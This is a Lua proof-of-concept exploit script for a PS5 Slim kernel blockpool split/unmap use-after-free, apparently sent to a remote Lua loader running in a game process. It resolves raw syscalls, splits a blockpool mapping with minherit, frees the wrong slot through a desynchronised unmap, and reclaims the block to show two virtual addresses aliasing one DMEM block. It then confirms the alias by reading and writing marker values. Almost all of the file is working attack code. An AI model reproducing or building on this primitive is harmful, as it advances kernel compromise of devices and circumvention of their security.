-- F1-B blockpool split/unmap UAF -> DMEM aliasing demo (remote_lua_loader, PS5 Slim 14.00, game process).
--
-- Mechanism (14.22/finding1-blockpool-analysis.md): minherit() on a sub-range splits the reservation
-- vm_map_entry; the tail gets start=clippoint, offset=(clippoint-S). blockpool_unmap/map compute the
-- object slot as (addr-start)>>16 and NEVER add offset -> after a split, an op on the tail hits the
-- WRONG slot. So unmap(tail) frees block A's slot while leaving block A's VA (S) with a live CPU-R/W
-- PTE = a stale writable mapping to a freed DMEM block. Reclaim it -> two VAs alias one physical block.
--
-- This demo is confined to OUR OWN pool/DMEM (no kernel object targeted yet). FAULT-SAFE: all post-split
-- accesses go through write()/read() copyin/copyout (EFAULT, never SIGSEGV). Worst case = game survives
-- with EFAULTs. KERNEL-reachability (does a freed block return to vm_phys) is a SEPARATE later test.
--
-- Run: python3 send_lua.py 192.168.48.93 9026 bp_alias.lua

syscall.resolve({
  getpid = 20, close = 6, ioctl = 0x36, mmap = 0x1dd, write = 4, read = 3,
  socketpair = 135, minherit = 250, blockpool_open = 0x28d, blockpool_map = 0x28e, blockpool_unmap = 0x28f,
})

local MAP_SHARED, PROT_MMAP = 1, 0x33
local AF_UNIX, SOCK_STREAM = 1, 1
local BP_EXPAND = 0xc020a801
local N, BLK, GPUVA_HI = 0x200000, 0x10000, 0x5000000000
local INHERIT_SHARE = 2

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
local function zero(p, n) for i = 0, n - 1, 8 do memory.write_qword(p + i, 0) end end
local function hexq(v) return string.format("0x%x", v) end

local SV = memory.alloc(8); zero(SV, 8)
local function sv0() return num(memory.read_dword(SV)) end
local function sv1() return num(memory.read_dword(SV + 4)) end

-- fault-safe: copyout `qword` TO addr. returns true if 8 bytes landed (addr CPU-writable).
local SRC = memory.alloc(8)
local function wmark(addr, qword)
  memory.write_qword(SRC, qword)
  syscall.write(sv0(), SRC, 8)
  return num(syscall.read(sv1(), addr, 8)) == 8
end
-- fault-safe: copyin 8 bytes FROM addr. returns the qword, or nil on EFAULT.
local RB = memory.alloc(8)
local function rmark(addr)
  if num(syscall.write(sv0(), addr, 8)) ~= 8 then return nil end
  zero(RB, 8); syscall.read(sv1(), RB, 8)
  return num(memory.read_qword(RB))
end
local function bind(bfd, va) return num(syscall.blockpool_map(va, BLK, 3, 3, 0)) end

function main()
  print("[AL] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION))
  if num(syscall.socketpair(AF_UNIX, SOCK_STREAM, 0, SV)) ~= 0 then print("[AL] socketpair FAIL"); return end

  local bfd = num(syscall.blockpool_open(0))
  local xp = memory.alloc(0x20); zero(xp, 0x20)
  memory.write_qword(xp + 0x00, N); memory.write_qword(xp + 0x10, GPUVA_HI)
  syscall.ioctl(bfd, BP_EXPAND, xp)
  local S = num(syscall.mmap(0, N, PROT_MMAP, MAP_SHARED, bfd, 0))
  print(string.format("[AL] bp_fd=%d S=%s", bfd, hexq(S)))
  if not (S > 0 and S < 0x800000000000) then print("[AL] mmap FAIL"); return end

  -- bind slot0 @ S (block A) and slot1 @ S+BLK (block B); mark them
  print(string.format("[AL] map slot0=%d slot1=%d", bind(bfd, S), bind(bfd, S + BLK)))
  print(string.format("[AL] markA ok=%s markB ok=%s", tostring(wmark(S, 0xA0A0A0A0A0A0A0A0)), tostring(wmark(S + BLK, 0xB0B0B0B0B0B0B0B0))))
  print(string.format("[AL] pre-split read S=%s S+BLK=%s", hexq(rmark(S) or -1), hexq(rmark(S + BLK) or -1)))

  -- split the reservation at S+BLK (clippoint): tail.start=S+BLK, tail.offset=BLK
  local mi = num(syscall.minherit(S + BLK, BLK, INHERIT_SHARE))
  print("[AL] minherit(S+BLK) ret=" .. mi .. " err=" .. errstr())

  -- desync'd unmap on the tail: slot=(S+BLK - start)>>16 = 0 -> frees block A's slot, PTE removed at S+BLK (block B).
  local um = num(syscall.blockpool_unmap(S + BLK, BLK, 0))
  print("[AL] blockpool_unmap(S+BLK) ret=" .. um .. " err=" .. errstr())
  print(string.format("[AL] post-unmap read S=%s S+BLK=%s", hexq(rmark(S) or -1), hexq(rmark(S + BLK) or -1)))

  -- reclaim: bind a fresh block at slot2 @ S+2*BLK; mark it C. If block A went to the free list LIFO,
  -- this reclaims A -> S (stale PTE to A) now shows C == ALIAS.
  print("[AL] reclaim slot2=" .. bind(bfd, S + 2 * BLK))
  print("[AL] markC ok=" .. tostring(wmark(S + 2 * BLK, 0xC0C0C0C0C0C0C0C0)))
  local sread = rmark(S)
  print(string.format("[AL] ALIAS CHECK: read S=%s (0xC0..=UAF alias to reclaimed block; 0xA0..=unchanged; nil=EFAULT)", hexq(sread or -1)))
  if sread == 0xC0C0C0C0C0C0C0C0 then
    -- bidirectional confirm: write via stale S, observe at the reclaimed VA
    wmark(S, 0xDEADBEEFDEADBEEF)
    print("[AL] BIDIR: wrote 0xDEADBEEF via S, read S+2*BLK=" .. hexq(rmark(S + 2 * BLK) or -1) .. " (0xDEADBEEF => UAF CONFIRMED)")
  end
  syscall.close(bfd)
  print("[AL] done")
end

main()
